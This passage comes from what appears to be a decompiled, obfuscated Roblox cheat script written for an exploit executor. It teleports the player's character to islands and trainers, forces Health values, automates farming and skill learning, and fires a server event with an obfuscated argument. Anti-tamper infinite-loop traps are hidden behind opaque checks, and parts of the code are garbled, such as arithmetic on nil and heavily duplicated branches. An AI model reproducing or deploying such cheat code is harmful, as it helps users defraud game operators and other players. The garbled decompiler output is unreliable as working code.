										r6_1 = upv1.Character:FindFirstChild("HumanoidRootPart")
										enabled = upv4.Enabled
										if enabled then
											local exitBranch = computeResult9()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										end
										break
									end
									enabled = upv4.Enabled
									if enabled then
										local exitBranch = computeResult9()
										if exitBranch == 1 then
											break
										elseif exitBranch == 2 then
											continue
										end
									end
									break
								end
								if loopExit2 ~= 1 then
									if loopExit2 == 2 then
										if tweenAboveFishmanIfLoaded() == 3 then
											return
										end
									elseif r6_1 then
										return runTweenAboveFishman()
									end
								end
							end
						end
					elseif r6_1 then
						if r6_1.Position.Y > -500 then
							TweenAboveFishman()
							return
						end
						upv3()
						r2_3 = TweenToCFrame
						r3_1 = { CFrame = r12 }
						r5_1 = getgenv().TweenSpeedMaster
						r3_1.Speed = r5_1 or 110
						r3_1.StopDistance = 2
						r3_1.TeleportOnClose = true
						r3_1.TeleportDistance = 4
						r3_1.Raycast = true
						r3_1.WalkOnWater = true
						r3_1.CancelIfAboveY = -500
						r2_3(r3_1)
						r11_1 = 0
						while true do
							local exitBranch = findHumanoidRootPart()
							if exitBranch == 1 then
								break
							elseif exitBranch == 2 then
								continue
							end
						end
						upv3()
						if upv1.Character then
							humanoidRootPart2 = upv1.Character:FindFirstChild("HumanoidRootPart")
							if humanoidRootPart2 and humanoidRootPart2.Position.Y > -500 then
								TweenAboveFishman()
								return
							end
						end
						return
					end
				end
			end
			TweenAboveFishman()
			return
		end
	end
	TweenToLeaveFishman = makeTweenToLeaveFishman()
	makeTweenToHaki = function()
		return function(...)
			local r19_1 = CFrame.new(
				-4248.22461,
				169.4823,
				-2992.00049,
				-0.862066627,
				6.65524595e-08,
				-0.506794989,
				8.61429186e-08,
				1,
				-1.52102313e-08,
				0.506794989,
				-5.67690286e-08,
				-0.862066627
			)
			if r22.Character then
				local child = r22.Character:FindFirstChild("HumanoidRootPart")
				if child and (child.Position.Y < -500) then
					if r166(2029) <= 321 then
						TweenToLeaveFishman()
						if not getgenv().haki then
							return
						end
						if not r22.Character then
							return
						end
						if not r22.Character:FindFirstChild("Humanoid") then
							return
						end
						if r22.Character.Humanoid.Health <= 0 then
							return
						end
					else
						while true do
						end
					end
				end
			end
			TweenToCFrame({
				CFrame = r19_1,
				Speed = getgenv().TweenSpeedMaster or 110,
				StopDistance = 5,
				TeleportOnClose = true,
				TeleportDistance = 5,
			})
		end
	end
	TweenToHaki = makeTweenToHaki()
	makeTweenToBecky = function()
		return function(...)
			TweenToCFrame({
				CFrame = CFrame.new(
					7733.95508,
					-2175.83203,
					-17222.3984,
					-0.299589157,
					4.20943245e-08,
					0.954068303,
					-3.16457545e-08,
					1,
					-5.40580238e-08,
					-0.954068303,
					-4.63874095e-08,
					-0.299589157
				),
				Speed = getgenv().TweenSpeedMaster or 110,
				StopDistance = 5,
				TeleportOnClose = true,
				TeleportDistance = 5,
			})
		end
	end
	TweenToBecky = makeTweenToBecky()
	TweenToImpelRaid = makeTweenToImpelRaid()
	getgenv().GroundRayDown = getgenv().GroundRayDown or 1000
	getgenv().GroundRayLift = getgenv().GroundRayLift or 3
	getgenv().GroundRayLayers = getgenv().GroundRayLayers or 8
	getgenv().GroundRayLog = getgenv().GroundRayLog ~= false
	getgenv().GroundDrops = getgenv().GroundDrops or 0
	getgenv().GroundRaySkipWater = getgenv().GroundRaySkipWater ~= false
	getgenv().GroundRayWaterHits = getgenv().GroundRayWaterHits or 0
	fab_pc13055 = function()
		return function(...)
			if getgenv().GroundRaySkipWater ~= false then
				while true do
					if r18 then
						if r18 ~= workspace then
							local r20 = string.lower(r18.Name)
							if string.find(r20, "ocean", 1, true) then
								return true
							end
							if string.find(r20, "water", 1, true) then
								return true
							end
							r18 = r18.Parent
							if R_1 <= 0 then
								if v_1 >= q_1 then
									continue
								end
								return false
							end
							if v_1 <= q_1 then
								continue
							end
							return false
						end
						break
					end
					return false
				end
				return false
			end
			return false
		end
	end
	local r141 = fab_pc13055()
	getgenv().isWaterPart = r141
	fab_pc13014 = function(upv2)
		return function(r8)
			if not r8 then
				return false
			end
			if upv2(r8) then
				getgenv().GroundRayWaterHits = (getgenv().GroundRayWaterHits or 0) + 1
				return false
			end
			local r3, r4 = pcall(function()
				if r8.CanCollide then
					if r8.Transparency >= 1 then
						return false
					end
					local collisionGroup = r8.CollisionGroup
					if collisionGroup and string.match(collisionGroup, "Barrier") then
						return false
					end
					return true
				end
				return false
			end)
			if r3 then
				return r4 == true
			end
			return r3
		end
	end
	local r142 = (fab_pc13014)(r141)
	getgenv().standableHit = r142
	fab_pc13018 = function(upv2)
		return function(r10, r11)
			r11 = r11 or {}
			if typeof(r10) == "CFrame" then
				r10 = r10.Position
			end
			if typeof(r10) ~= "Vector3" then
				return nil
			end
			local r8 = tonumber(r11.Drop) or getgenv().GroundRayDown or 1000
			local r12 = tonumber(r11.Layers) or getgenv().GroundRayLayers or 8
			local r6 = RaycastParams.new()
			if r11.Include then
				r6.FilterType = Enum.RaycastFilterType.Include
				r6.FilterDescendantsInstances = r11.Include
			else
				r6.FilterType = Enum.RaycastFilterType.Exclude
				r6.FilterDescendantsInstances = r11.Exclude or {}
			end
			r6.IgnoreWater = true
			local r12_1
			local function raycast3()
				while true do
					if r8 <= 0 then
						return nil
					end
					r12_1 = workspace:Raycast(r10, Vector3.new(0, -r8, 0), r6)
					if r12_1 then
						if r12_1.Instance then
							if upv2(r12_1.Instance) then
								return r12_1.Position, r12_1.Instance
							end
							r8 = r8 - r10.Y - r12_1.Position.Y - 0.05
							r10 = Vector3.new(r10.X, r12_1.Position.Y - 0.05, r10.Z)
							if R_1 <= 0 then
								if v_1 >= q_1 then
									continue
								end
								return nil
							end
							if v_1 <= q_1 then
								continue
							end
							return nil
						end
						return nil
					end
					break
				end
				return nil
			end
			if 1 <= 0 then
				if 1 >= r12 then
					return raycast3()
				end
			elseif 1 <= r12 then
				return raycast3()
			end
			return nil
		end
	end
	local r144_2 = (fab_pc13018)(r142)
	fab_pc13019 = function(upv2, upv3)
		return function(r28, r29, r30)
			local r5, humanoidRootPart, position, r4, r1_1, r2_1, r3, r1, r2, r1_2, r6_2
			local function updateGroundDrops()
				if humanoidRootPart.Parent then
					position = humanoidRootPart.Position
					r4 = nil
					if not r30.Include then
						r4 = { r5 }
						r1_1, r2_1, r3 = ipairs(r30.Exclude or {})
						for _, r3_1 in r1_1, r2_1, r3 do
							if r3_1 then
								r4[#r4 + 1] = r3_1
							end
						end
						if upv2 >= 7708 then
							while true do
							end
						end
					end
					r1, r2 = upv3(position, { Include = r30.Include, Exclude = r4, Drop = r30.Drop })
					if r1 then
						r29 = r29 or getgenv().GroundRayLift or 3
						r1_2 = CFrame.new(r1 + Vector3.new(0, r29, 0))
						r6_2 = function()
							r5:PivotTo(r1_2)
						end
						if pcall(r6_2) then
							getgenv().GroundDrops = (getgenv().GroundDrops or 0) + 1
							if getgenv().GroundRayLog ~= false then
								if 1 <= tick() - (getgenv().LastGroundRayLog or 0) then
									getgenv().LastGroundRayLog = tick()
									return r1_2, r2
								end
								return r1_2, r2
							end
							return r1_2, r2
						end
						return nil
					end
					return nil
				end
				return nil
			end
			if r30 then
				if r28 then
					r5 = r28
					humanoidRootPart = r5:FindFirstChild("HumanoidRootPart")
					if humanoidRootPart then
						return updateGroundDrops()
					end
				else
					r5 = getgenv().tpCharacter()
					if r5 then
						humanoidRootPart = r5:FindFirstChild("HumanoidRootPart")
						if humanoidRootPart then
							return updateGroundDrops()
						end
					end
				end
			else
				r30 = {}
				if r28 then
					r5 = r28
					humanoidRootPart = r5:FindFirstChild("HumanoidRootPart")
					if humanoidRootPart then
						return updateGroundDrops()
					end
				else
					r5 = getgenv().tpCharacter()
					if r5 then
						humanoidRootPart = r5:FindFirstChild("HumanoidRootPart")
						if humanoidRootPart then
							if humanoidRootPart.Parent then
								position = humanoidRootPart.Position
								r4 = nil
								if not r30.Include then
									r4 = { r5 }
									r1_1, r2_1, r3 = ipairs(r30.Exclude or {})
									for _, r3_1 in r1_1, r2_1, r3 do
										if r3_1 then
											r4[#r4 + 1] = r3_1
										end
									end
									if upv2 >= 7708 then
										while true do
										end
									end
								end
								r1, r2 = upv3(position, { Include = r30.Include, Exclude = r4, Drop = r30.Drop })
								if r1 then
									r1_2 = CFrame.new(r1 + Vector3.new(0, r29 or getgenv().GroundRayLift or 3, 0))
									r6_2 = function()
										r5:PivotTo(r1_2)
									end
									if pcall(r6_2) then
										getgenv().GroundDrops = (getgenv().GroundDrops or 0) + 1
										if getgenv().GroundRayLog ~= false then
											if 1 <= tick() - (getgenv().LastGroundRayLog or 0) then
												getgenv().LastGroundRayLog = tick()
												return r1_2, r2
											end
											return r1_2, r2
										end
										return r1_2, r2
									end
									return nil
								end
								return nil
							end
							return nil
						end
					end
				end
			end
			return nil
		end
	end
	local r149 = (fab_pc13019)(r65, r144)
	getgenv().IslandTopMargin = tonumber(getgenv().IslandTopMargin) or 20
	getgenv().IslandAirHover = tonumber(getgenv().IslandAirHover) or 30
	getgenv().IslandSurfaceDepth = tonumber(getgenv().IslandSurfaceDepth) or 150
	getgenv().IslandSeaLifts = getgenv().IslandSeaLifts or 0
	makeGetSafeCFrameToGo = function(upv2, upv3, upv4)
		return function(r6)
			local islands = workspace:FindFirstChild("Islands")
			if islands then
				local r9_1 = islands:FindFirstChild(r6)
				if not r9_1 then
					return nil
				end
				local r1_1, r2 = pcall(function()
					return r9_1:GetPivot()
				end)
				local r20 = r2
				if r1_1 then
					if r20 then
						local r1_2, r4_1, r3 = pcall(function()
							local s4, s5 = r9_1:GetBoundingBox()
							return s4, s5
						end)
						if r1_2 and r4_1 and r3 and r3.Y > 0 then
							local r1_4 = getgenv().IslandTopMargin or 20
							local r6_2 = r4_1.Position.Y + r3.Y / 2 + r1_4
							local r27 = r3.Y + r1_4 + 200
							local r18 = getgenv().GroundRayLift or 3
							local r11 = function()
								if getgenv().GroundRayLog ~= false then
									if tick() - (getgenv().LastIslandGroundLog or 0) < 1 then
										return
									end
									getgenv().LastIslandGroundLog = tick()
									return
								end
							end
							local r12_1, r13 = upv2(r20.Position + Vector3.new(0, 2, 0), { Include = { r9_1 }, Drop = r27 })
							local r1_5 = r13
							if r12_1 then
								r11(r12_1, 3482790, r1_5, "Rayed down from its pivot onto the ground")
								return CFrame.new(r12_1 + Vector3.new(0, r18, 0)), "island ground"
							end
							for _, r3_3 in ipairs({ r20.Position, r4_1.Position }) do
								local r12_2, r13_1 = upv2(Vector3.new(r3_3.X, r6_2, r3_3.Z), { Include = { r9_1 }, Drop = r27 })
								local r4_2 = r13_1
								if r12_2 then
									r11(r12_2, 3482790, r4_2, string.format("Nothing standable straight down from its pivot, so rayed down from Y %d over its top instead and landed on top of", math.floor(r6_2)))
									return CFrame.new(r12_2 + Vector3.new(0, r18, 0)), "island ground"
								end
							end
						end
						local position = r20.Position
						local r10 = upv3
						local r1_3 = upv3
						if r10 then
							r1_3 = upv3()
						end
						local r3_1 = getgenv().IslandAirHover or 30
						local r2_2 = getgenv().IslandSurfaceDepth or 150
						if upv4 then
							if (not (type(r1_3) ~= "number" or not (position.Y < r1_3 + r3_1))) and r1_3 - r2_2 < position.Y then
								Vector3.new(position.X, r1_3 + r3_1, position.Z)
								return "floor", nil, table.pack(5937, 26, 1, 5937, 29, 0, 5937, 4, 3, 5937, 31, 1)
							end
							if getgenv().GroundRayLog ~= false and (tick() - (getgenv().LastIslandStreamLog or 0) >= 1) then
								getgenv().LastIslandStreamLog = tick()
							end
							return CFrame.new(position), "its pivot, waiting for it to stream in"
						end
						return
					end
					return nil
				end
				return nil
			end
			return nil
		end
	end
	getgenv().GetSafeCFrameToGo = (makeGetSafeCFrameToGo)(r144, r97, r167)
	getgenv().TPIslandKill = getgenv().TPIslandKill ~= false
	r2_230 = getgenv().TPIslandOrderVer
	makeTpCharacter = function()
		return function(...)
			local character = r22.Character
			if character and character.Parent then
				return character
			end
			local child = workspace:FindFirstChild("PlayerCharacters")
			if child then
				local child_2 = child:FindFirstChild(r22.Name)
				if child_2 then
					return child_2
				end
			end
			return nil
		end
	end
	fab_pc7727 = function()
		return function(r34)
			pcall(function()
				game:GetService("StarterGui"):SetCore("SendNotification", { Title = "Teleport", Text = tostring(r34), Duration = 6 })
			end)
		end
	end
	makeLoopIslandTP = function()
		return function(r29, r30, r31, r32)
			local r6 = getgenv()
			if not r30 then
				r6.TPNotice("Your Humanoid is not ready to teleport yet")
				return false
			end
			local r7 = {}
			r6.TPIslandLoopToken = r7
			r6.StartTweenIsland = false
			local r9 = function()
				local s1 = r6.TPIslandLoopToken == r7
				if s1 then
					s1 = r6.tpCharacter() == r29
					if s1 then
						s1 = r29.Parent
						if s1 then
							s1 = r31.Parent
							if s1 then
								return r30.Parent
							end
						end
					end
				end
				return s1
			end
			local tPIslandSetHP = tonumber(r6.TPIslandSetHP)
			if tPIslandSetHP then
				if 0 < tPIslandSetHP and r30.Health < tPIslandSetHP then
					local r1_2 = pcall(function()
						r30.Health = math.min(tPIslandSetHP, r30.MaxHealth)
					end)
					r6.TPIslandHeals = (r6.TPIslandHeals or 0) + 1
				end
			else
				if 0 < 100 and r30.Health < 100 then
					local r1_3 = pcall(function()
						r30.Health = math.min(100, r30.MaxHealth)
					end)
					r6.TPIslandHeals = (r6.TPIslandHeals or 0) + 1
				end
			end
			local r1_1 = os.clock()
			local loopExit = nil
			while r9(213055635) do
				if r30.Health <= 0 then
					loopExit = 1
					break
				elseif r32() then
					task.wait()
					local r2_2 = os.clock() - r1_1
					local tPIslandHold = r6.TPIslandHold
					if tPIslandHold then
						if tPIslandHold <= r2_2 then
							loopExit = 3
							break
						end
					elseif r2_2 >= 0.38 then
						loopExit = 3
						break
					end
				else
					loopExit = 2
					break
				end
			end
			if loopExit == 1 then
				return false
			end
			if loopExit == 2 then
				return false
			end
			if loopExit == 3 then
				if r9(213055635) then
					if r30.Health <= 0 then
						return false
					end
					local r1_4, r2_3 = pcall(function()
						r30.Health = 0
					end)
					if not r1_4 then
						r6.TPNotice("Reset failed: " .. tostring(r2_3))
					end
					local r2_4 = tonumber(r6.TPIslandHoldAfter)
					local r4_3, r5_3
					if not (r2_4) then
						r2_4 = 0.1
					end
					if r1_4 and 0 < r2_4 then
						r4_3 = os.clock()
						r5_3 = 0
						while r9(213055635) and r32() do
							r5_3 += 1
							task.wait()
							if not (r2_4 <= os.clock() - r4_3) then
								continue
							end
							break
						end
						r6.TPIslandAfterHolds = (r6.TPIslandAfterHolds or 0) + 1
						return r1_4
					end
					return r1_4
				end
				return false
			end
			return false
		end
	end
	makeTPToIsland = function(upv1, upv3, upv4, upv5, upv6, upv7, upv8)
		return function(r33)
			r33 = r33 or getgenv().TPIsland
			local r6, r800001
			if type(r33) ~= "table" then
				r6 = r33
			else
				r800001 = nil + 515533773 - 515533773
				r6 = upv1(r33)[1]
			end
			if not r6 or r6 == "" then
				upv3("Pick a destination in Select Island (TP) first")
				return false
			end
			if r6 ~= "None" then
				local r7 = upv4(r6)
				local r5, r3, r1_2, r2_1, r36_1, r37_1, islands, r33_2, r8, r1_4, r1_5, r7_1, r10, r38_2, r1_7, r1_8, r12, r11, r1_9
				local function fab_1()
					return function()
						if r7_1 and r3 ~= "island ground" then
							local s5_1, s6_1 = upv6(r6)
							if s5_1 then
								r5 = s5_1
								r3 = s6_1
							end
						end
						local s5, s6 = pcall(function()
							r37_1.CFrame = r5
							r37_1.AssemblyLinearVelocity = Vector3.zero
							r37_1.AssemblyAngularVelocity = Vector3.zero
						end)
						if s5 then
							r10 = 4028222574
							if r7_1 and r3 == "island ground" then
								local s8 = upv8(r2_1, nil, { Include = { r8 } })
								if s8 then
									r5 = s8
								end
							end
							return true
						end
						upv3("Move failed: " .. tostring(s6))
						return false
					end
				end
				local function findHumanoidRootPart2()
					if r7 then
						r1_2 = getgenv().TPIslandLog ~= false
					end
					if upv7 then
						pcall(upv7)
					end
					r2_1 = getgenv().tpCharacter()
					if r2_1 then
						r36_1 = r2_1:FindFirstChildOfClass("Humanoid")
						r37_1 = r2_1:FindFirstChild("HumanoidRootPart")
					else
						r36_1 = r2_1
						r37_1 = r2_1
					end
					if not r37_1 or not r37_1.Parent then
						upv3("Your character is not ready to teleport yet")
						return false
					end
					islands = workspace:FindFirstChild("Islands")
					if islands then
						r33_2 = islands:FindFirstChild(r6)
						if not r33_2 then
							r8 = nil
							r1_4 = r8 ~= nil
							if r1_4 then
								r1_5 = not r7
								if r7 then
									r7_1 = r1_5
								else
									r7_1 = (r6 ~= "Fishman Teleporter") and getgenv().IslandDropToGround ~= false
								end
							else
								r7_1 = r1_4
							end
							r10 = r800001 + 4100430860
							r38_2 = fab_1()
							r1_7 = getgenv()
							r10 = bit32.bxor(r10, 408708030)
							if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
								r1_8 = getgenv()
								r12 = getgenv().TPIslandTrips or 0
								r1_8.TPIslandTrips = r12 + 1
								r11 = false
								r1_9 = getgenv().TPIslandLog ~= r11
								return true
							end
							return false
						end
						r8 = r33_2
					else
						r8 = nil
					end
					r1_4 = r8 ~= nil
					if r1_4 then
						r1_5 = not r7
						if r7 then
							r7_1 = r1_5
						else
							r7_1 = (r6 ~= "Fishman Teleporter") and getgenv().IslandDropToGround ~= false
						end
					else
						r7_1 = r1_4
					end
					r10 = r800001 + 4100430860
					r38_2 = fab_1()
					r1_7 = getgenv()
					r10 = bit32.bxor(r10, 408708030)
					if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
						r1_8 = getgenv()
						r12 = getgenv().TPIslandTrips or 0
						r1_8.TPIslandTrips = r12 + 1
						r11 = false
						r1_9 = getgenv().TPIslandLog ~= r11
						return true
					end
					return false
				end
				if r7 then
					if typeof(r7) ~= "Vector3" then
						r5 = r7
					else
						r5 = CFrame.new(r7)
					end
					r3 = "a fixed spot, exactly"
					r7 = r5
					if r5 then
						return findHumanoidRootPart2()
					end
				elseif r6 ~= "Fishman Teleporter" then
					local r34, r35 = upv6(r6)
					r5 = r34
					r3 = r35
					if r5 then
						return findHumanoidRootPart2()
					end
				else
					local r1_1 = workspace:FindFirstChild("AreaTeleporters")
					local r2_2
					local function checkFishmanLoaded()
						if not (upv5 <= 4205) then
							upv3("Neither Fishman Part2 nor Part is loaded in this session")
							return 3, 3, false
						end
						while true do
						end
					end
					local function requireFishmanLoaded()
						local exitBranch, v1, v2 = checkFishmanLoaded()
						if exitBranch == 3 then
							return v1, v2
						end
					end
					local function findFirstChild2()
						r33_2 = islands:FindFirstChild(r6)
						if r33_2 then
							r8 = r33_2
							r1_4 = r8 ~= nil
							if r1_4 then
								r1_5 = not r7
								if r7 then
									r7_1 = r1_5
								else
									r7_1 = (r6 ~= "Fishman Teleporter") and getgenv().IslandDropToGround ~= false
								end
							else
								r7_1 = r1_4
							end
							r10 = r800001 + 4100430860
							r38_2 = fab_1()
							r1_7 = getgenv()
							r10 = bit32.bxor(r10, 408708030)
							if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
								r1_8 = getgenv()
								r12 = getgenv().TPIslandTrips or 0
								r1_8.TPIslandTrips = r12 + 1
								r11 = false
								r1_9 = getgenv().TPIslandLog ~= r11
								return true
							end
							return false
						end
						r8 = nil
						r1_4 = r8 ~= nil
						if r1_4 then
							r1_5 = not r7
							if r7 then
								r7_1 = r1_5
							else
								r7_1 = (r6 ~= "Fishman Teleporter") and getgenv().IslandDropToGround ~= false
							end
						else
							r7_1 = r1_4
						end
						r10 = r800001 + 4100430860
						r38_2 = fab_1()
						r1_7 = getgenv()
						r10 = bit32.bxor(r10, 408708030)
						if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
							r1_8 = getgenv()
							r12 = getgenv().TPIslandTrips or 0
							r1_8.TPIslandTrips = r12 + 1
							r11 = false
							r1_9 = getgenv().TPIslandLog ~= r11
							return true
						end
						return false
					end
					if r1_1 then
						r1_1 = r1_1:FindFirstChild("FirstSea")
						local function sharedStep3()
							r1_5 = not r7
							if r7 then
								r7_1 = r1_5
							else
								r7_1 = (r6 ~= "Fishman Teleporter") and getgenv().IslandDropToGround ~= false
							end
						end
						local function findPortalPart()
							r2_2 = r1_1:FindFirstChild("Part")
							if r2_2 and r2_2:IsA("BasePart") then
								r5 = r2_2.CFrame
								r3 = "the portal part, exactly"
								if r5 then
									if r7 then
										r1_2 = getgenv().TPIslandLog ~= false
									end
									if upv7 then
										pcall(upv7)
									end
									r2_1 = getgenv().tpCharacter()
									if r2_1 then
										r36_1 = r2_1:FindFirstChildOfClass("Humanoid")
										r37_1 = r2_1:FindFirstChild("HumanoidRootPart")
									else
										r36_1 = r2_1
										r37_1 = r2_1
									end
									if not r37_1 or not r37_1.Parent then
										upv3("Your character is not ready to teleport yet")
										return 3, false
									end
									islands = workspace:FindFirstChild("Islands")
									local function setTPIslandTrips()
										r1_8 = getgenv()
										r12 = getgenv().TPIslandTrips or 0
										r1_8.TPIslandTrips = r12 + 1
										r11 = false
										r1_9 = getgenv().TPIslandLog ~= r11
										return 3, true
									end
									if islands then
										r33_2 = islands:FindFirstChild(r6)
										if r33_2 then
											r8 = r33_2
											r1_4 = r8 ~= nil
											if r1_4 then
												sharedStep3()
											else
												r7_1 = r1_4
											end
											r10 = r800001 + 4100430860
											r38_2 = fab_1()
											r1_7 = getgenv()
											r10 = bit32.bxor(r10, 408708030)
											if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
												return setTPIslandTrips()
											end
											return 3, false
										end
										r8 = nil
										r1_4 = r8 ~= nil
										if r1_4 then
											sharedStep3()
										else
											r7_1 = r1_4
										end
										r10 = r800001 + 4100430860
										r38_2 = fab_1()
										r1_7 = getgenv()
										r10 = bit32.bxor(r10, 408708030)
										if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
											return setTPIslandTrips()
										end
										return 3, false
									end
									r8 = nil
									r1_4 = r8 ~= nil
									if r1_4 then
										sharedStep3()
									else
										r7_1 = r1_4
									end
									r10 = r800001 + 4100430860
									r38_2 = fab_1()
									r1_7 = getgenv()
									r10 = bit32.bxor(r10, 408708030)
									if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
										return setTPIslandTrips()
									end
									return 3, false
								end
							else
								local exitBranch, v1, v2 = checkFishmanLoaded()
								if exitBranch == 3 then
									return v1, v2
								end
							end
						end
						if r1_1 then
							r1_1 = r1_1:FindFirstChild("Fishman")
							if r1_1 then
								r2_2 = r1_1:FindFirstChild("Part2")
								if r2_2 and r2_2:IsA("BasePart") then
									if r2_2:IsA("BasePart") then
										r5 = r2_2.CFrame
										r3 = "the portal part, exactly"
										if r5 then
											if r7 then
												r1_2 = getgenv().TPIslandLog ~= false
											end
											if upv7 then
												pcall(upv7)
											end
											r2_1 = getgenv().tpCharacter()
											if r2_1 then
												r36_1 = r2_1:FindFirstChildOfClass("Humanoid")
												r37_1 = r2_1:FindFirstChild("HumanoidRootPart")
											else
												r36_1 = r2_1
												r37_1 = r2_1
											end
											if not r37_1 or not r37_1.Parent then
												upv3("Your character is not ready to teleport yet")
												return false
											end
											islands = workspace:FindFirstChild("Islands")
											if islands then
												return findFirstChild2()
											end
											r8 = nil
											r1_4 = r8 ~= nil
											if r1_4 then
												sharedStep3()
											else
												r7_1 = r1_4
											end
											r10 = r800001 + 4100430860
											r38_2 = fab_1()
											r1_7 = getgenv()
											r10 = bit32.bxor(r10, 408708030)
											if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
												r1_8 = getgenv()
												r12 = getgenv().TPIslandTrips or 0
												r1_8.TPIslandTrips = r12 + 1
												r11 = false
												r1_9 = getgenv().TPIslandLog ~= r11
												return true
											end
											return false
										end
									else
										local exitBranch, v1 = requireFishmanLoaded()
										if exitBranch == 3 then
											return v1
										end
									end
								elseif r1_1 then
									local exitBranch, v1 = findPortalPart()
									if exitBranch == 3 then
										return v1
									end
								else
									local exitBranch, v1 = requireFishmanLoaded()
									if exitBranch == 3 then
										return v1
									end
								end
							elseif r1_1 then
								local exitBranch, v1 = findPortalPart()
								if exitBranch == 3 then
									return v1
								end
							else
								local exitBranch, v1 = requireFishmanLoaded()
								if exitBranch == 3 then
									return v1
								end
							end
						elseif r1_1 then
							local exitBranch, v1 = findPortalPart()
							if exitBranch == 3 then
								return v1
							end
						else
							local exitBranch, v1 = requireFishmanLoaded()
							if exitBranch == 3 then
								return v1
							end
						end
					elseif r1_1 then
						r2_2 = r1_1:FindFirstChild("Part")
						if r2_2 and r2_2:IsA("BasePart") then
							r5 = r2_2.CFrame
							r3 = "the portal part, exactly"
							if r5 then
								if r7 then
									r1_2 = getgenv().TPIslandLog ~= false
								end
								if upv7 then
									pcall(upv7)
								end
								r2_1 = getgenv().tpCharacter()
								if r2_1 then
									r36_1 = r2_1:FindFirstChildOfClass("Humanoid")
									r37_1 = r2_1:FindFirstChild("HumanoidRootPart")
								else
									r36_1 = r2_1
									r37_1 = r2_1
								end
								if not r37_1 or not r37_1.Parent then
									upv3("Your character is not ready to teleport yet")
									return false
								end
								islands = workspace:FindFirstChild("Islands")
								if islands then
									return findFirstChild2()
								end
								r8 = nil
								r1_4 = r8 ~= nil
								if r1_4 then
									r1_5 = not r7
									if r7 then
										r7_1 = r1_5
									else
										r7_1 = r6 ~= "Fishman Teleporter" and getgenv().IslandDropToGround ~= false
									end
								else
									r7_1 = r1_4
								end
								r10 = r800001 + 4100430860
								r38_2 = fab_1()
								r1_7 = getgenv()
								r10 = bit32.bxor(r10, 408708030)
								if r1_7.LoopIslandTP(r2_1, r36_1, r37_1, r38_2) then
									getgenv().TPIslandTrips = (getgenv().TPIslandTrips or 0) + 1
									r11 = false
									r1_9 = getgenv().TPIslandLog ~= r11
									return true
								end
								return false
							end
						else
							local exitBranch, v1 = requireFishmanLoaded()
							if exitBranch == 3 then
								return v1
							end
						end
					else
						local exitBranch, v1 = requireFishmanLoaded()
						if exitBranch == 3 then
							return v1
						end
					end
				end
				return false
			end
			upv3("Pick a destination in Select Island (TP) first")
			return false
		end
	end
	fab_pc7562 = function()
		return function(...)
			while task.wait() do
				if not (getgenv().StartTweenIsland and getgenv().CurrentIsland) then
					continue
				end
				TweenToCFrame({
					CFrame = r150(getgenv().CurrentIsland),
					Speed = getgenv().TweenSpeedIsland or 70,
					StopDistance = 5,
					TeleportOnClose = true,
					TeleportDistance = 5,
				})
				while true do
					task.wait()
					local Enabled = r69.Enabled
					local r4_1 = not Enabled
					if Enabled then
						if getgenv().StartTweenIsland then
							continue
						end
						break
					end
					if r4_1 then
						break
					end
				end
				if not getgenv().StartTweenIsland then
					r70()
				end
			end
		end
	end
	fab_pc7564 = function()
		return function(...)
			local child = r135:FindFirstChild("HUD")
			if child then
				local child_2 = child:FindFirstChild("Main")
				if child_2 then
					local child_3 = child_2:FindFirstChild("Peli")
					if child_3 then
						local child_4 = child_3:FindFirstChild("TextLabel")
						if child_4 then
							local r6_4 = tonumber((child_4.Text:gsub("[^%d]", "")))
							if r6_4 then
								return r6_4
							end
							return 0
						end
					end
				end
				return 0
			end
			return 0
		end
	end
	makeTweenToGeppo = function()
		return function(...)
			TweenToCFrame({
				CFrame = CFrame.new(
					-3086.46582,
					94.5435104,
					-11755.8984,
					-0.632746458,
					4.36771952e-09,
					-0.774359047,
					-2.32661677e-08,
					1,
					2.46517491e-08,
					0.774359047,
					3.36146719e-08,
					-0.632746458
				),
				Speed = getgenv().TweenSpeedMaster or 110,
				StopDistance = 5,
				TeleportOnClose = true,
				TeleportDistance = 5,
			})
		end
	end
	fab_pc7568 = function(upv1, upv3, upv4, upv5, upv6)
		return function(...)
			while task.wait(0.5) do
				if not (getgenv().GetGeppo and not getgenv().autofarm and not getgenv().haki and not getgenv().AutoFishing and not getgenv().AutoMerchant and not getgenv().Glide) then continue end
				local r6 = Level() or 0
				local r7 = upv1()
				if r6 < 125 or r7 < 50000 then
					task.wait(1)
				elseif not upv3.Enabled then
					local r9 = upv4:FindFirstChild("Stats" .. upv5.Name)
					if r9 then
						local skills = r9:FindFirstChild("Skills")
						if skills then
							local skyWalk = skills:FindFirstChild("skyWalk")
							if skyWalk and skyWalk.Value ~= true then
								local yi = workspace:FindFirstChild("NPCs"):FindFirstChild("Yi")
								if yi and yi:FindFirstChild("HumanoidRootPart") then
									game:GetService("ReplicatedStorage"):WaitForChild("Events"):WaitForChild("learnStyle"):FireServer(unpack({ "g\127mCux\127@fu}zqf" }))
								else
									TweenToGeppo()
									while true do
										task.wait(1)
										local enabled = upv3.Enabled
										local r7_1 = not enabled
										if enabled then
											if getgenv().GetGeppo then
												continue
											end
											break
										elseif r7_1 then
											break
										end
									end
									if not getgenv().GetGeppo then
										upv6()
									end
								end
							end
						end
					end
				end
			end
		end
	end
	makeTweenToFishing = function()
		return function(...)
			local state = 1
			local r6, r7, r8, r8_2, health
			while true do
				local function runTweenToCFrame()
					TweenToCFrame({
						CFrame = r6,
						Speed = getgenv().TweenSpeedFishing or 110,
						StopDistance = 5,
						TeleportOnClose = true,
						TeleportDistance = 5,
					})
					return
				end
				local function runTweenToLeaveFishman()
					if not (r69.Enabled) then
						TweenToLeaveFishman()
					end
					task.wait(1)
					r8_2 = r22.Character
					if r8_2 then
						r8_2 = r22.Character:FindFirstChild("HumanoidRootPart")
						if r22.Character then
							state = 13
						else
							state = 17
						end
					elseif r22.Character then
						state = 13
					else
						state = 17
					end
				end
				if state == 1 then
					if game.PlaceId ~= 7465136166 then
						if game.PlaceId ~= 116480749200627 then
							if game.PlaceId ~= 3978370137 then
								getgenv().FishingSpotCF = nil
								return
							end
							r6 = CFrame.new(
								-1343.58374,
								4.12497234,
								-4965.4873,
								0.300642163,
								0.000258832733,
